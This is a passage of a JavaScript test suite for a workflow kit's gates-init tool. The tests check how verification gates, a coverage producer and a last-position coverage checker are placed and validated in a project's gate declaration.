  it('a SECOND canonical checker under a different id is REFUSED', () => {
    mkProject({
      scripts: {},
      config: COUNCIL,
      gates: { gates: [{ id: 'suite', title: 'S', cmd: PRODUCER_BODY }, { id: 'cov', title: 'C', cmd: CANONICAL_CHECKER_CMD }] },
    });
    const before = gatesRaw();
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply', '--only', 'coverage-check'], io), 1);
    assert.match(io.out.join('\n'), /canonical coverage checker/i, 'the refusal names the duplicate checker');
    assert.equal(gatesRaw(), before, 'the declaration is untouched');
  });

  it('the node --test fixture still applies the pair: producer first, coverage-check LAST (characterization)', () => {
    mkProject({ scripts: { test: 'node --test', lint: 'eslint .' }, config: COUNCIL });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 0, io.out.join('\n'));
    const { gates } = loadDeclaration(cwd);
    assert.deepEqual(gates.map((g) => g.id), ['test', 'lint', 'review-state', 'coverage-check']);
    assert.equal(matchesCoverageProducer(gates[0].cmd), true, 'the applied suite gate really produces the lcov');
    assert.deepEqual(coverageDeclarationDefects(gates, cwd), [], 'the written declaration satisfies the invariant');
  });
});

const PLACED_REVIEW_STATE = { id: 'review-state', title: 'Review state', cmd: 'node "/kit/tools/review-state.mjs" --check' };
const PLACED_OTHER_SUITE = { id: 'own-suite', title: 'Own suite', cmd: 'pnpm vitest run --coverage', lcovProducer: true };
const PLACED_BETWEEN = { id: 'between', title: 'Between', cmd: 'true' };
const PLACED_FIRST = { id: 'zeta', title: 'First new entry', cmd: 'eslint .' };
const PLACED_SECOND = { id: 'alpha', title: 'Second new entry', cmd: 'tsc --noEmit' };
const PLACED_CHECKER = { id: 'coverage-check', title: 'Coverage check', cmd: CANONICAL_CHECKER_CMD };
const SECOND_CHECKER = { ...PLACED_CHECKER, id: 'second-checker' };
const PLACEMENTS = [
  {
    name: 'the CI row directly before the checker: the new entries stand before the row, in their order, against code that puts them between the two',
    existing: [PLACED_REVIEW_STATE, CI_ROW, PLACED_CHECKER],
    added: [PLACED_FIRST, PLACED_SECOND],
    expected: [PLACED_REVIEW_STATE, PLACED_FIRST, PLACED_SECOND, CI_ROW, PLACED_CHECKER],
  },
  {
    name: 'a gate between the CI row and the checker: directly before the checker, against code that looks for the row anywhere',
    existing: [PLACED_REVIEW_STATE, CI_ROW, PLACED_BETWEEN, PLACED_CHECKER],
    added: [PLACED_FIRST, PLACED_SECOND],
    expected: [PLACED_REVIEW_STATE, CI_ROW, PLACED_BETWEEN, PLACED_FIRST, PLACED_SECOND, PLACED_CHECKER],
  },
  {
    name: 'a marked row of another command before the checker: directly before the checker, against code that reads the marker',
    existing: [PLACED_REVIEW_STATE, PLACED_OTHER_SUITE, PLACED_CHECKER],
    added: [PLACED_FIRST, PLACED_SECOND],
    expected: [PLACED_REVIEW_STATE, PLACED_OTHER_SUITE, PLACED_FIRST, PLACED_SECOND, PLACED_CHECKER],
  },
  {
    name: 'the CI row last with no checker after it: at the end, against code that never asks for the checker',
    existing: [PLACED_REVIEW_STATE, CI_ROW],
    added: [PLACED_FIRST, PLACED_SECOND],
    expected: [PLACED_REVIEW_STATE, CI_ROW, PLACED_FIRST, PLACED_SECOND],
  },
  {
    name: 'a new checker beside a new gate: the checker alone goes to the end, against code that puts every new entry before the row',
    existing: [PLACED_REVIEW_STATE, CI_ROW, PLACED_CHECKER],
    added: [SECOND_CHECKER, PLACED_FIRST],
    expected: [PLACED_REVIEW_STATE, PLACED_FIRST, CI_ROW, PLACED_CHECKER, SECOND_CHECKER],
  },
];

// spec:ci-suite/S3
describe('placeEntries over a declaration that holds the CI row', () => {
  for (const { name, existing, added, expected } of PLACEMENTS) {
    it(name, () => {
      assert.deepEqual(gatesInit.placeEntries(existing, added, cwd), expected);
    });
  }
});

describe('gates-declaration — the written-declaration coverage invariant (the pure rule)', () => {
  const checker = (id) => ({ id, title: 'C', cmd: CANONICAL_CHECKER_CMD });
  const producer = { id: 'suite', title: 'S', cmd: PRODUCER_BODY };
  const plain = { id: 'lint', title: 'L', cmd: 'eslint .' };

  it('no checker at all is not a defect — coverage is optional', () => {
    assert.deepEqual(coverageDeclarationDefects([plain, producer], HERE), []);
  });

  it('a checker with no producer, a checker that is not last, and two checkers are each a named defect', () => {
    assert.deepEqual(coverageDeclarationDefects([plain, checker('coverage-check')], HERE).map((d) => d.kind), ['no-producer']);
    assert.deepEqual(coverageDeclarationDefects([producer, checker('coverage-check'), plain], HERE).map((d) => d.kind), ['checker-not-last']);
    assert.deepEqual(
      coverageDeclarationDefects([producer, checker('cov'), checker('coverage-check')], HERE).map((d) => d.kind),
      ['duplicate-checker'],
      'the duplicate is reported first — it is the defect the user must resolve before order or production matter',
    );
  });

  it('a NEAR-MISS producer does not satisfy the rule (the closed predicate decides, not a substring)', () => {
    const nearMiss = { id: 'suite', title: 'S', cmd: 'echo "$AW_GIT_DIR/agent-workflow-lcov.info" && node --test test/*.mjs' };
    assert.deepEqual(coverageDeclarationDefects([nearMiss, checker('coverage-check')], HERE).map((d) => d.kind), ['no-producer']);
  });

  // The lcovProducer marker reaches this rule through the ONE gate-level predicate, so the whole
  // rule — production, ORDER, the checker's inability to pair with itself — holds over it unchanged.
  it('a MARKER-paired declaration satisfies the rule, and only the literal true does', () => {
    const marked = (marker) => ({ id: 'suite', title: 'S', cmd: 'pnpm vitest run --coverage', lcovProducer: marker });
    assert.deepEqual(coverageDeclarationDefects([marked(true), checker('coverage-check')], HERE), []);
    assert.deepEqual(coverageDeclarationDefects([marked(false), checker('coverage-check')], HERE).map((d) => d.kind), ['no-producer']);
    assert.deepEqual(coverageDeclarationDefects([marked('true'), checker('coverage-check')], HERE).map((d) => d.kind), ['no-producer']);
  });

  it('a marker on the CHECKER ITSELF never self-pairs — a gate cannot produce the lcov it reads', () => {
    const selfMarked = { ...checker('coverage-check'), lcovProducer: true };
    assert.deepEqual(coverageDeclarationDefects([plain, selfMarked], HERE).map((d) => d.kind), ['no-producer']);
  });

  it('a MARKED producer declared AFTER the checker refuses exactly like a recognized one — ORDER is the rule', () => {
    const marked = { id: 'suite', title: 'S', cmd: 'pnpm vitest run --coverage', lcovProducer: true };
    assert.deepEqual(coverageDeclarationDefects([checker('coverage-check'), marked], HERE).map((d) => d.kind), ['checker-not-last']);
  });
});

// ── Phase 1.5: the screen-out note states its consequence ─────────────────────────────

describe('gates-init — an offer with zero project-verification gates says so', () => {
  it('the monorepo-shaped fixture (every gate-class body screened out) states the consequence in plain words', () => {
    mkProject({ scripts: { test: 'turbo run test', lint: 'turbo run lint', build: 'turbo run build' }, config: COUNCIL });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /screened out/, 'the screened bodies are still named');
    assert.match(text, /no project-verification gate/i, 'the consequence is stated, not left to inference');
    assert.doesNotMatch(text, /turbo run/, 'no screened-out command body is echoed back');
  });

  it('a normal fixture with a real suite gate carries no such statement', () => {
    mkProject({ scripts: { test: 'node --test' }, config: COUNCIL });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    assert.doesNotMatch(io.out.join('\n'), /no project-verification gate/i);
  });

  it('an UNREADABLE declaration is a THIRD state — never counted as "no project gate declared", and given no advice it cannot justify', () => {
    // The gates array is empty because the file could not be PARSED, not because the project
    // declared nothing; claiming the matrix proves only kit checkers would be a fresh false report.
    mkProject({ scripts: { test: 'turbo run test' }, config: COUNCIL, gates: '{ not json' });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /offer adds no project-verification gate/i, 'the offer-level fact is still stated');
    assert.match(text, /could not be read/, 'and the unreadable declaration is named separately');
    assert.doesNotMatch(text, /would prove only/, 'the matrix claim needs a READ declaration to be true');
    assert.doesNotMatch(text, /declare your own/, 'advice over a file we could not read is guesswork');
  });

  it('when the DECLARATION already carries a project gate the note narrows to the offer — it never claims the matrix proves nothing', () => {
    mkProject({
      scripts: { test: 'turbo run test' },
      config: COUNCIL,
      gates: { gates: [{ id: 'suite', title: 'S', cmd: `${PRODUCER_BODY} test/*.test.mjs` }] },
    });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /offer adds no project-verification gate/i, 'the offer-level fact is still stated');
    assert.doesNotMatch(text, /would prove only/, 'but the matrix claim is FALSE here — a declared suite gate runs');
  });
});

// ── the fill on a FOREIGN project (the suite the closed producer world cannot express) ──

describe('gates-init — the fill over a project whose primary suite is not a `node --test` form', () => {
  // The builder's temp root is used as a project ROOT here, and the deployment preflight refuses a
  // symlinked one — on a host whose tmp dir is a link (macOS /tmp) the raw path is exactly that.
  const foreign = (options) => {
    const fixture = buildForeignFixture(options);
    return { ...fixture, root: realpathSync(fixture.root) };
  };
  const councilAt = (rel = join('docs', 'ai', 'orchestration.json')) => ({ [rel]: `${JSON.stringify(COUNCIL, null, 2)}\n` });

  it('a screened-out suite body leaves the checker candidate WITHHELD, by name', () => {
    const fx = foreign({ extraFiles: councilAt() });
    try {
      const offer = buildOffer(fx.root);
      assert.ok(!offer.entries.some((e) => e.id === 'coverage-check'), 'no checker is offered over a project with no producer');
      assert.ok(offer.notes.some((n) => /screened out/.test(n)), `the vitest body is named as screened: ${offer.notes.join(' | ')}`);
      assert.ok(checkerWithheldNote(offer), `and the withhold states the fact and the remedy: ${offer.notes.join(' | ')}`);
      assert.doesNotMatch(offer.notes.join('\n'), new RegExp(FOREIGN_TEST_SCRIPT.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')), 'no screened body is echoed back');
    } finally {
      fx.teardown();
    }
  });

  it('an ALLOWLISTED foreign suite IS offered — and still never counts as the producer', () => {
    // The sharp edge: `vitest run` passes the body allowlist, so a suite gate really is offered. Only
    // the ONE self-contained `node --test` body is rewritten into the producer form, so the offer
    // cannot make this project's suite write the lcov — and the checker stays withheld over it.
    const fx = foreign({ testScript: 'vitest run', extraFiles: councilAt() });
    try {
      const offer = buildOffer(fx.root);
      const suite = offer.entries.find((e) => e.id === 'test');
      assert.ok(suite, `the allowlisted suite body is offered: ${offer.entries.map((e) => e.id).join(', ')}`);
      assert.equal(matchesCoverageProducer(suite.cmd), false, 'the offered suite claims nothing about the lcov');
      assert.ok(!offer.entries.some((e) => e.id === 'coverage-check'), 'so the checker is still not offered');
      assert.ok(checkerWithheldNote(offer), offer.notes.join(' | '));
    } finally {
      fx.teardown();
    }
  });

  it('a merge over a MARKER-carrying declaration validates, places the checker LAST and preserves the marker byte-for-byte', () => {
    const marked = { id: 'suite', title: 'Suite', cmd: FOREIGN_TEST_SCRIPT, lcovProducer: true };
    const fx = foreign({ gates: [marked], extraFiles: councilAt() });
    try {
      const offer = buildOffer(fx.root);
      assert.ok(offer.entries.some((e) => e.id === 'coverage-check'), 'the DECLARED claim is what unlocks the checker candidate');
      const result = applyFill({ cwd: fx.root }, {});
      assert.equal(result.outcome, 'written');
      const raw = readFileSync(join(fx.root, GATES_REL), 'utf8');
      assert.match(raw, /"lcovProducer": true/, 'the marker survives in the written bytes');
      const written = JSON.parse(raw).gates;
      assert.deepEqual(written[0], marked, 'the marked entry round-trips key for key — the fill is add-only');
      assert.deepEqual(written.map((g) => g.id), ['suite', 'review-state', 'coverage-check']);
      validateDeclaration({ gates: written });
      assert.equal(isFinalCapableDeclaration(written, fx.root), true, 'the written declaration is one --final accepts');
      assert.equal(coverageProducerPrecedes(written, written.length - 1), true, 'and the claimed producer precedes the checker');
    } finally {
      fx.teardown();
    }
  });
});

const RUN_REL = 'scripts/agent-workflow/run.mjs';
const REPORTER_REL = 'scripts/agent-workflow/test-reporter/reporter.mjs';
const UPGRADE = '/agent-workflow-kit upgrade';
const guardNotes = (offer) => offer.notes.filter((note) => note.includes(UPGRADE));
// The guard's remedies, by the kind of the first failing path (spec coverage-producer, the guard).
const ABSENT_REMEDY = `is absent — the kit's upgrade places the kit folder only where Node evidence stands (a root package.json, or a kit script): add one if this project runs Node, then run ${UPGRADE}.`;
const WRONG_KIND_REMEDY = `is not what the kit writes there — a directory, a link, or a file where a folder belongs — beside which the specs op writes nothing: clear it by hand first, then run ${UPGRADE}`;
const EARLIER_REMEDY = 'differs from this kit\'s';
const VENDORED_MARKED = { id: 'vendored-cov', title: 'V', cmd: 'node tools/coverage-check.mjs --check', lcovProducer: true };
const placeVendored = () => { mkdirSync(join(cwd, 'tools'), { recursive: true }); writeFileSync(join(cwd, 'tools', 'coverage-check.mjs'), readFileSync(join(HERE, 'coverage-check.mjs'))); };

describe('spec:coverage-producer/S3 the offer writes the command body only while the guard holds', () => {
  it('with the bundled run.mjs and a regular reporter it emits node --test as execCmdFor(pm, the body) for npm, pnpm and yarn, the checker over it', () => {
    for (const [lockfile, exec] of [[undefined, NPM_EXEC], ['pnpm-lock.yaml', PNPM_EXEC], ['yarn.lock', YARN_EXEC]]) {
      rmSync(join(cwd, 'pnpm-lock.yaml'), { force: true });
      mkProject({ scripts: { test: 'node --test' }, lockfile, config: COUNCIL });
      const offer = buildOffer(cwd);
      assert.deepEqual(offer.entries.map((e) => [e.id, e.cmd]).slice(0, 1), [['test', exec(PRODUCER_BODY)]], String(lockfile));
      assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state', 'coverage-check']);
      assert.deepEqual([offer.guardWithheld, guardNotes(offer)], [[], []], 'nothing withheld on the guard');
    }
  });

  // Each failing state of the guard, in its order: run.mjs a regular file byte-equal to the kit's bundled one, then the reporter a regular file.
  const STATES = [
    ['run.mjs absent', RUN_REL, ABSENT_REMEDY, () => rmSync(join(cwd, RUN_REL))],
    ['run.mjs a directory', RUN_REL, WRONG_KIND_REMEDY, () => { rmSync(join(cwd, RUN_REL)); mkdirSync(join(cwd, RUN_REL)); }],
    ['run.mjs a symlink to an identical file', RUN_REL, WRONG_KIND_REMEDY, () => {
      mkdirSync(join(cwd, 'elsewhere'));
      writeFileSync(join(cwd, 'elsewhere', 'run.mjs'), readFileSync(join(cwd, RUN_REL)));
      rmSync(join(cwd, RUN_REL));
      symlinkSync(join(cwd, 'elsewhere', 'run.mjs'), join(cwd, RUN_REL));
    }],
    ['run.mjs an earlier kit\'s bytes', RUN_REL, EARLIER_REMEDY, () => writeFileSync(join(cwd, RUN_REL), `${readFileSync(join(cwd, RUN_REL), 'utf8')}// an earlier kit\n`)],
    ['run.mjs absent and the reporter absent', RUN_REL, ABSENT_REMEDY, () => { rmSync(join(cwd, RUN_REL)); rmSync(join(cwd, REPORTER_REL)); }],
    ['the reporter absent', REPORTER_REL, ABSENT_REMEDY, () => rmSync(join(cwd, REPORTER_REL))],
    ['scripts/agent-workflow a regular file', 'scripts/agent-workflow', WRONG_KIND_REMEDY, () => { rmSync(join(cwd, 'scripts', 'agent-workflow'), { recursive: true }); writeFileSync(join(cwd, 'scripts', 'agent-workflow'), 'x\n'); }],
  ];

  for (const [state, path, remedy, breakGuard] of STATES) {
    it(`${state}: no node --test script, one note naming its id, ${path} and its remedy, the checker withheld with its fact and remedy`, () => {
      mkProject({ scripts: { 'test:unit': 'node --test', lint: 'eslint .' }, config: COUNCIL });
      breakGuard();
      const offer = buildOffer(cwd);
      assert.deepEqual(offer.entries.map((e) => e.id), ['lint', 'review-state'], 'no node --test script, no dead checker');
      assert.deepEqual(offer.guardWithheld, [{ id: 'test-unit', path }], 'the withhold is a returned field, never note text alone');
      const notes = guardNotes(offer);
      assert.equal(notes.length, 1, offer.notes.join(' | '));
      for (const word of ['test-unit', `${path} `, remedy]) assert.ok(notes[0].includes(word), `the note names ${word}: ${notes[0]}`);
      assert.equal(/clear it by hand/.test(notes[0]), remedy === WRONG_KIND_REMEDY, `only a wrong-kind path is named as cleared by hand first: ${notes[0]}`);
      assert.ok(checkerWithheldNote(offer), `the checker's note carries the fact and the remedy: ${offer.notes.join(' | ')}`);
    });
  }

  it('with only a marked canonical or vendored coverage checker declared and no offered producer, the coverage-check candidate is withheld', () => {
    for (const checker of [{ id: 'cov', title: 'C', cmd: CANONICAL_CHECKER_CMD, lcovProducer: true }, VENDORED_MARKED]) {
      mkProject({ scripts: { lint: 'eslint .' }, config: COUNCIL, gates: { gates: [checker] } });
      placeVendored();
      const offer = buildOffer(cwd);
      assert.ok(!offer.entries.some((e) => e.id === 'coverage-check'), `${checker.id} claims the checker, so it is no producer: ${offer.entries.map((e) => e.id).join(', ')}`);
      assert.ok(checkerWithheldNote(offer), `${checker.id}: the note carries the fact and the remedy: ${offer.notes.join(' | ')}`);
    }
  });

  it('the preview prints the note; a declared producer still unlocks the checker; a vitest script is screened as before', () => {
    mkProject({ scripts: { test: 'node --test', 'test:vitest': 'vitest run' }, config: COUNCIL, gates: { gates: [{ id: 'suite', title: 'S', cmd: `${PRODUCER_BODY} t/*.test.mjs` }] }, kit: false });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test-vitest', 'review-state', 'coverage-check']);
    assert.equal(offer.entries[0].cmd, NPM_EXEC('vitest run'));
    assert.deepEqual(offer.guardWithheld, [{ id: 'test', path: RUN_REL }]);
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    assert.ok(io.out.join('\n').includes(UPGRADE), 'the preview carries the note');
  });
});

describe('spec:coverage-producer/S7 the no-producer defect: one fact, and the upgrade for a movable earlier form', () => {
  const checker = { id: 'coverage-check', title: 'C', cmd: CANONICAL_CHECKER_CMD };
  const UPGRADE_WORDS = 'it moves an earlier kit\'s gate with no question, or a line of its report names what stops it';
  const VERIFIES_NOTHING = /verif(?:y|ies|ying) nothing|certif(?:y|ies|ying) nothing/;
  const noProducer = (gate) => {
    const defects = coverageDeclarationDefects([gate, checker], cwd);
    assert.deepEqual(defects.map((d) => d.kind), ['no-producer'], gate.cmd);
    assert.ok(defects[0].message.includes(POSITIONAL_FACT) && !VERIFIES_NOTHING.test(defects[0].message), `the fact, never verifies nothing: ${defects[0].message}`);
    return defects[0].message;
  };
  // The projects the route is read in: Node evidence, none, and run.mjs a directory — the kit predicts nothing about the run.
  const PROJECTS = [() => mkProject({}), () => mkdirSync(join(cwd, 'docs', 'ai'), { recursive: true }), () => { mkProject({}); rmSync(join(cwd, RUN_REL)); mkdirSync(join(cwd, RUN_REL)); }];

  it('a retired-form gate with a path-shaped tail then the checker names the gates-migration step of the upgrade, in every project state', async () => {
    const { RETIRED_COVERAGE_FLAG_SETS: [v2, v1] } = await import('./coverage-producer.mjs');
    for (const [state, setUp] of PROJECTS.entries()) {
      rmSync(cwd, { recursive: true, force: true }); mkdirSync(cwd); setUp();
      for (const gate of [{ id: 'unit-tests', title: 'U', cmd: `node --test ${v2} tests/*.test.mjs` }, { id: 'project-check-42', title: 'P', cmd: NPM_EXEC(`node --test ${v1}`) }]) {
        const message = noProducer(gate);
        for (const word of ['gates-migration', UPGRADE, UPGRADE_WORDS]) assert.ok(message.includes(word), `state ${state}: the message names ${word}: ${message}`);
      }
    }
  });

  it('a flagged tail, a plain node --test gate and a vendored checker marked lcovProducer, each then the checker, carry the remedy and name no upgrade', async () => {
    const { RETIRED_COVERAGE_FLAG_SETS: [v2] } = await import('./coverage-producer.mjs');
    mkProject({});
    placeVendored();
    for (const gate of [{ id: 'unit-tests', title: 'U', cmd: `node --test ${v2} --test-concurrency=1 tests/*.test.mjs` }, { id: 'unit-tests', title: 'U', cmd: 'node --test tests/*.test.mjs' }, VENDORED_MARKED]) {
      const message = noProducer(gate);
      assert.ok(message.includes(CHECKER_REMEDY) && !message.includes('gates-migration') && !message.includes(UPGRADE), `the remedy, no upgrade: ${message}`);
    }
  });
});

describe("spec:kit-lint-adopt/S8 gates-init's kitLintCandidate: no record offers nothing; a refused record is a note naming it; a record whose suppressions file does not stand is a note naming kit-lint.lost and no candidate; a record with its suppressions file offers kit-lint with the exec form of KIT_LINT_BODY, withheld with its note for an unverified family; buildOffer places it after source-size and before coverage-check, applyFill places it before a trailing checker, and an offer holding it carries no no-verification note", () => {
  const statePath = 'docs/ai/kit-lint-state.json';
  const suppressionsPath = 'docs/ai/kit-lint-suppressions.json';
  const record = JSON.stringify({ schema: 1, checked: { 'no-var': 'a'.repeat(64) } });
  const writeRecord = (text = record) => writeFileSync(join(cwd, statePath), text);
  const adoptFixture = () => {
    writeRecord();
    writeFileSync(join(cwd, suppressionsPath), '{}');
  };

  it('offers neither candidate nor note over no record', () => {
    mkProject();
    assert.deepEqual(gatesInit.kitLintCandidate(cwd), { candidate: null, note: null });
  });

  it('withholds a malformed record and names it', () => {
    mkProject();
    writeRecord('{');
    const { candidate, note } = gatesInit.kitLintCandidate(cwd);
    assert.equal(candidate, null);
    assert.ok(note.includes(statePath), note);
    assert.match(note, /JSON/i);
  });

  for (const kind of ['absent', 'directory']) {
    it(`withholds a ${kind} suppressions file with the lost step`, () => {
      mkProject();
      writeRecord();
      if (kind === 'directory') mkdirSync(join(cwd, suppressionsPath));
      const { candidate, note } = gatesInit.kitLintCandidate(cwd);
      assert.equal(candidate, null);
      assert.match(note, /kit-lint\.lost/);
    });
  }

  it('withholds the candidate naming the cause when the suppressions file cannot be read', () => {
    mkProject();
    adoptFixture();
    const lstat = (path, ...rest) => {
      if (path === join(cwd, suppressionsPath)) throw Object.assign(new Error('EACCES: refused'), { code: 'EACCES' });
      return lstatSync(path, ...rest);
    };
    const { candidate, note } = gatesInit.kitLintCandidate(cwd, { lstat });
    assert.equal(candidate, null);
    assert.ok(note.includes(suppressionsPath) && note.includes('EACCES'), note);
  });

  for (const pm of ['npm', 'pnpm', 'yarn', 'bun']) {
    it(`uses the verified exec form or its note for ${pm}`, async () => {
      mkProject({ packageManager: pm });
      adoptFixture();
      const { KIT_LINT_BODY, KIT_LINT_TITLE } = await import('./kit-lint-adopt/index.mjs');
      assert.equal(KIT_LINT_BODY, 'eslint --config scripts/agent-workflow/kit-lint/config.mjs --suppressions-location docs/ai/kit-lint-suppressions.json .');
      const { cmd, note } = gatesInit.execCmdFor(pm, KIT_LINT_BODY);
      const expected = cmd === null ? { candidate: null, note } : { candidate: { id: 'kit-lint', title: KIT_LINT_TITLE, cmd }, note: null };
      assert.deepEqual(gatesInit.kitLintCandidate(cwd, pm === 'bun' ? { packageManager: pm } : {}), expected);
    });
  }

  it('places the lint candidate after source-size and before coverage-check', () => {
    mkProject({ scripts: { test: 'node --test' }, config: COUNCIL });
    adoptFixture();
    writeFileSync(join(cwd, 'docs/ai/source-size.json'), JSON.stringify({ schema: 2, roots: ['src'], extensions: ['.mjs'], baseline: {}, aggregate: { src: { lines: 0, reason: 'initial adoption' } } }));
    const ids = buildOffer(cwd).entries.map(({ id }) => id);
    assert.deepEqual(ids.slice(-3), ['source-size', 'kit-lint', 'coverage-check']);
  });

  it('fills before a trailing checker and keeps the matrix final-capable', () => {
    mkProject({ gates: { gates: [
      { id: 'suite', title: 'Suite', cmd: PRODUCER_BODY },
      { id: 'review-state', title: 'Review state', cmd: `node "${join(HERE, 'review-state.mjs')}" --check` },
      { id: 'coverage-check', title: 'Coverage', cmd: CANONICAL_CHECKER_CMD },
    ] } });
    adoptFixture();
    assert.equal(applyFill({ cwd, onlyIds: ['kit-lint'] }).outcome, 'written');
    const entries = JSON.parse(gatesRaw()).gates;
    assert.deepEqual(entries.map(({ id }) => id), ['suite', 'review-state', 'kit-lint', 'coverage-check']);
    assert.equal(isFinalCapableDeclaration(entries, cwd), true);
  });

  it('counts the kit lint gate as project verification, not a kit checker', () => {
    mkProject();
    adoptFixture();
    const offer = buildOffer(cwd);
    const entry = offer.entries.find(({ id }) => id === 'kit-lint');
    assert.ok(entry, 'kit-lint is offered');
    assert.equal(isKitOwnedCheckerGate(entry, cwd), false);
    assert.doesNotMatch(offer.notes.join('\n'), /no project-verification gate/);
  });
});
